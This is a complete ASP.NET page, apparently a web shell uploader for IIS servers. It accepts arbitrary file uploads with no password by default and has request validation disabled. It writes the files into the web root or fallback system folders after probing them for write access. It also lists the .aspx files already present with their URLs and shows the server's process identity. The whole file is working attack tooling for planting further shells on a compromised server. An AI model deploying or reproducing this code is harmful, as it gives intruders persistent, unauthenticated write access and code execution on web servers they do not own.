<%@ Page Language="C#" ValidateRequest="false" EnableViewStateMac="false" %>
<%@ Import Namespace="System.IO" %>
<%@ Import Namespace="System.Text" %>
<script runat="server">

    // ---- knobs ------------------------------------------------------------
    const string PASSWORD = "";                       // "" = no gate
    const long   MAX_BYTES = 40L * 1024 * 1024;       // per file

    // Tried in order when the page's own folder is not writable.
    static readonly string[] FALLBACKS = new string[] {
        @"C:\inetpub\wwwroot",
        @"C:\Windows\Temp",
        @"C:\ProgramData",
        @"C:\Users\Public"
    };

    // ---- helpers ----------------------------------------------------------
    static string H(string s)
    {
        if (s == null) return "";
        return s.Replace("&", "&amp;").Replace("<", "&lt;").Replace(">", "&gt;")
                .Replace("\"", "&quot;");
    }

    static string SafeName(string name)
    {
        if (string.IsNullOrEmpty(name)) return "file.bin";
        name = name.Replace("\\", "/");
        int cut = name.LastIndexOf('/');
        if (cut >= 0) name = name.Substring(cut + 1);
        foreach (char bad in Path.GetInvalidFileNameChars())
            name = name.Replace(bad, '_');
        name = name.Trim().Trim('.');
        if (name.Length == 0) return "file.bin";
        if (name.Length > 120) name = name.Substring(name.Length - 120);
        return name;
    }

    static bool CanWrite(string dir)
    {
        try
        {
            if (string.IsNullOrEmpty(dir) || !Directory.Exists(dir)) return false;
            string probe = Path.Combine(dir, "wl_io_" + Guid.NewGuid().ToString("N") + ".tmp");
            using (FileStream fs = new FileStream(probe, FileMode.Create, FileAccess.Write))
                fs.WriteByte(0x41);
            File.Delete(probe);
            return true;
        }
        catch { return false; }
    }

    string OwnDir()
    {
        try
        {
            string phys = Request.PhysicalPath;               // this file's path
            if (!string.IsNullOrEmpty(phys))
                return Path.GetDirectoryName(phys);
        }
        catch { }
        try { return Server.MapPath("."); } catch { }
        return null;
    }

    // Physical folder for an uploaded file: explicit choice, own folder, then
    // the fallback list -- first one that answers a real write wins.
    string PickDir(string requested, out string why)
    {
        why = "";
        if (!string.IsNullOrEmpty(requested))
        {
            if (!Path.IsPathRooted(requested))
                requested = Path.Combine(OwnDir(), requested);
            if (CanWrite(requested)) return requested;
            why = "requested folder is not writable: " + requested + "; ";
        }
        string own = OwnDir();
        if (CanWrite(own)) return own;
        if (!string.IsNullOrEmpty(own)) why += "own folder not writable: " + own + "; ";
        foreach (string dir in FALLBACKS)
            if (CanWrite(dir)) return dir;
        return null;
    }

    string UrlFor(string physical)
    {
        try
        {
            string root = Request.PhysicalApplicationPath;    // web app root
            if (root != null && physical.StartsWith(root, StringComparison.OrdinalIgnoreCase))
            {
                string rel = physical.Substring(root.Length).Replace('\\', '/');
                string app = Request.ApplicationPath;
                if (app == null) app = "/";
                return app.TrimEnd('/') + "/" + rel;
            }
        }
        catch { }
        return null;
    }

    void ListExisting(string dir)
    {
        Response.Write("<h3>In " + H(dir) + "</h3><table class=b>");
        try
        {
            string[] files = Directory.GetFiles(dir, "*.aspx");
            Array.Sort(files, StringComparer.OrdinalIgnoreCase);
            if (files.Length == 0)
                Response.Write("<tr><td>(no .aspx here)</td></tr>");
            foreach (string f in files)
            {
                FileInfo fi = new FileInfo(f);
                string url = UrlFor(f);
                Response.Write("<tr><td><a href=\"" + H(url == null ? f : url) + "\" target=_blank>"
                    + H(fi.Name) + "</a></td><td>" + fi.Length + " bytes</td><td>"
                    + fi.LastWriteTime.ToString("yyyy-MM-dd HH:mm") + "</td></tr>");
            }
        }
        catch (Exception ex) { Response.Write("<tr><td>list error: " + H(ex.Message) + "</td></tr>"); }
        Response.Write("</table>");
    }

    void RenderForm(string message, string colour)
    {
        string own = OwnDir();
        StringBuilder sb = new StringBuilder();
        sb.Append("<html><head><meta charset=utf-8><title>uploader</title><style>");
        sb.Append("body{background:#0d0f13;color:#c4c8ce;font:13px/1.45 Consolas,monospace;padding:18px}");
        sb.Append("h2,h3{color:#ff3038;font-weight:600;margin:18px 0 8px}");
        sb.Append("a{color:#ff3038;text-decoration:none}a:hover{text-decoration:underline}");
        sb.Append("table.b{border-collapse:collapse;margin:6px 0 14px}");
        sb.Append("table.b td{border:1px solid #343a43;padding:4px 10px}");
        sb.Append("input[type=text],input[type=password]{background:#191d24;border:1px solid #343a43;");
        sb.Append("color:#f5f5f5;padding:5px 7px;width:520px}");
        sb.Append("input[type=submit]{background:#d71920;border:0;color:#fff;padding:7px 16px;");
        sb.Append("font-weight:600;cursor:pointer}input[type=submit]:hover{background:#ff3038}");
        sb.Append(".m{color:#858b95}.ok{color:#ff3038}.er{color:#990f18}");
        sb.Append("</style></head><body>");
        sb.Append("<h2>uploader</h2>");
        sb.Append("<div class=m>app root: " + H(Request.PhysicalApplicationPath)
                  + " &middot; this page: " + H(own) + " &middot; writable: "
                  + (CanWrite(own) ? "yes" : "no") + " &middot; identity: "
                  + H(System.Security.Principal.WindowsIdentity.GetCurrent().Name) + "</div>");
        if (!string.IsNullOrEmpty(message))
            sb.Append("<p class=" + colour + ">" + H(message) + "</p>");
        sb.Append("<form method=post enctype=\"multipart/form-data\">");
        sb.Append("<input type=hidden name=act value=1>");
        sb.Append("<p>files &nbsp;<input type=file name=f multiple size=60></p>");
        sb.Append("<p>folder &nbsp;<input type=text name=dir placeholder=\"empty = this page's folder, then "
                  + "C:\\inetpub\\wwwroot, %TEMP% ...\"></p>");
        sb.Append("<p>password &nbsp;<input type=password name=pw size=24></p>");
        sb.Append("<p><input type=submit value=\"upload\"></p>");
        sb.Append("</form>");
        Response.Write(sb.ToString());
        ListExisting(own);
        Response.Write("</body></html>");
    }

    void Page_Load(object sender, EventArgs e)
    {
        Response.ContentType = "text/html";
        Response.Charset = "utf-8";

        // No ViewState in this form, so IsPostBack stays false on a plain POST.
        if (Request.Form["act"] != "1")
        {
            RenderForm("", "");
            return;
        }

        if (PASSWORD.Length > 0 && Request.Form["pw"] != PASSWORD)
        {
            RenderForm("wrong password", "er");
            return;
        }

        if (Request.Files.Count == 0)
        {
            RenderForm("no file in the request", "er");
            return;
        }

        StringBuilder log = new StringBuilder();
        int ok = 0, bad = 0;
        string why = "";
        string dir = PickDir(Request.Form["dir"], out why);
        if (dir == null)
        {
            RenderForm("no writable folder found: " + why, "er");
            return;
        }

        for (int i = 0; i < Request.Files.Count; i++)
        {
            HttpPostedFile f = Request.Files[i];
            if (f == null || f.ContentLength <= 0) continue;

            string name = SafeName(f.FileName);
            string target = Path.Combine(dir, name);
            if (f.ContentLength > MAX_BYTES)
            {
                log.Append("<p class=er>" + H(name) + ": " + f.ContentLength
                           + " bytes is over the " + MAX_BYTES + " byte limit (not saved)</p>");
                bad++;
                continue;
            }
            try
            {
                f.SaveAs(target);
                FileInfo fi = new FileInfo(target);
                if (!fi.Exists || fi.Length != f.ContentLength)
                    throw new Exception("size on disk " + (fi.Exists ? fi.Length : 0)
                                        + " != uploaded " + f.ContentLength);

                string url = UrlFor(target);
                ok++;
                log.Append("<p class=ok>ok &nbsp;" + H(name) + " &nbsp;" + fi.Length + " bytes<br>"
                           + "<span class=m>" + H(target) + "</span>");
                if (url != null)
                    log.Append("<br><a href=\"" + H(url) + "\" target=_blank>" + H(url) + "</a>");
                log.Append("</p>");
            }
            catch (Exception ex)
            {
                bad++;
                log.Append("<p class=er>fail &nbsp;" + H(name) + " &nbsp;" + H(ex.Message)
                           + "<br><span class=m>" + H(target) + "</span></p>");
            }
        }

        Response.Write("<html><head><meta charset=utf-8><title>uploader</title>"
            + "<style>body{background:#0d0f13;color:#c4c8ce;font:13px/1.45 Consolas,monospace;padding:18px}"
            + "a{color:#ff3038;text-decoration:none}h2{color:#ff3038;margin:0 0 10px}"
            + ".m{color:#858b95}.ok{color:#ff3038}.er{color:#990f18}</style></head><body>");
        Response.Write("<h2>uploader &mdash; " + ok + " saved, " + bad + " failed</h2>");
        Response.Write("<p class=m>folder: " + H(dir) + (why.Length > 0 ? " &nbsp;(" + H(why) + ")" : "") + "</p>");
        Response.Write(log.ToString());
        Response.Write("<p><a href=\"" + H(Request.Path) + "\">&larr; back to the form</a></p>");
        ListExisting(dir);
        Response.Write("</body></html>");
    }

</script>
